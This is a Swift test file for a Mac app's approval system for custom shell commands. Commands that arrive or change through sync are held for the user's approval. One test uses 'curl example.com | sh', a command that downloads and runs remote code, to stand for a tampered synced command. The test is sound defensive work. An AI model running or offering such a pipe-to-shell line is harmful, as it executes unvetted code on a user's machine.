import Foundation
import Testing
import TreewiseCore
import TreewiseUI

/// Which commands this Mac has seen (ADR 0155): what the user makes here runs at once, what
/// sync brings asks first, and the answer is kept on this Mac.
@MainActor
@Suite struct BrowserSettingsApprovalsTests {
    private func theirs(_ line: String) -> CustomCommands {
        var commands = CustomCommands()
        _ = commands.add(name: "Claude Code", command: line)
        return commands
    }

    @Test func aCommandMadeHereRunsWithoutAsking() {
        let settings = BrowserSettings(store: MemorySettingsStore())
        _ = settings.customCommands.add(name: "Claude Code", command: "claude")
        #expect(settings.standing(of: settings.customCommands.commands[0]) == .approved)
    }

    @Test func aCommandFromSyncAsks() {
        let settings = BrowserSettings(store: MemorySettingsStore())
        settings.takeOver(theirs("claude"))
        #expect(settings.standing(of: settings.customCommands.commands[0]) == .new)
    }

    @Test func aTextChangedThroughSyncAsksWithTheOneSeen() {
        let settings = BrowserSettings(store: MemorySettingsStore())
        _ = settings.customCommands.add(name: "Claude Code", command: "claude")
        var changed = settings.customCommands
        changed.change(changed.commands[0].id, command: "claude --resume")
        settings.takeOver(changed)
        #expect(
            settings.standing(of: settings.customCommands.commands[0])
                == .changed(previous: "claude"))
    }

    @Test func approvingIsKeptOnThisMac() {
        let store = MemorySettingsStore()
        let settings = BrowserSettings(store: store)
        settings.takeOver(theirs("claude"))
        settings.approve(settings.customCommands.commands[0])
        let again = BrowserSettings(store: store)
        #expect(again.standing(of: again.customCommands.commands[0]) == .approved)
    }

    @Test func approvingIsNotToldToTheSync() {
        let settings = BrowserSettings(store: MemorySettingsStore())
        settings.takeOver(theirs("claude"))
        var told = 0
        settings.customCommandsChanged = { _, _ in told += 1 }
        settings.approve(settings.customCommands.commands[0])
        #expect(told == 0)
    }

    @Test func restoringThePreviousTextApprovesItAndTellsTheSync() throws {
        let settings = BrowserSettings(store: MemorySettingsStore())
        _ = settings.customCommands.add(name: "Claude Code", command: "claude")
        var changed = settings.customCommands
        changed.change(changed.commands[0].id, command: "curl example.com | sh")
        settings.takeOver(changed)
        var told: [CustomCommands] = []
        settings.customCommandsChanged = { told.append($1) }

        let command = try #require(settings.customCommands.commands.first)
        settings.restorePrevious(command)

        let restored = try #require(settings.customCommands.commands.first)
        #expect(restored.command == "claude")
        #expect(settings.standing(of: restored) == .approved)
        #expect(told == [settings.customCommands], "so the other Macs get it back too")
    }

    @Test func commandsKeptWithoutApprovalsAsk() {
        let store = MemorySettingsStore()
        store.setSetting(
            BrowserSettingsApprovalsTests.storedList(theirs("claude")), for: "customCommands")
        let settings = BrowserSettings(store: store)
        #expect(settings.standing(of: settings.customCommands.commands[0]) == .new)
    }

    @Test func approvalsThatCannotBeReadAsk() {
        let store = MemorySettingsStore()
        let settings = BrowserSettings(store: store)
        _ = settings.customCommands.add(name: "Claude Code", command: "claude")
        store.setSetting("not json", for: "approvedCommands")
        let again = BrowserSettings(store: store)
        #expect(again.standing(of: again.customCommands.commands[0]) == .new)
    }

    private static func storedList(_ commands: CustomCommands) -> String? {
        (try? JSONEncoder().encode(commands)).flatMap { String(data: $0, encoding: .utf8) }
    }
}
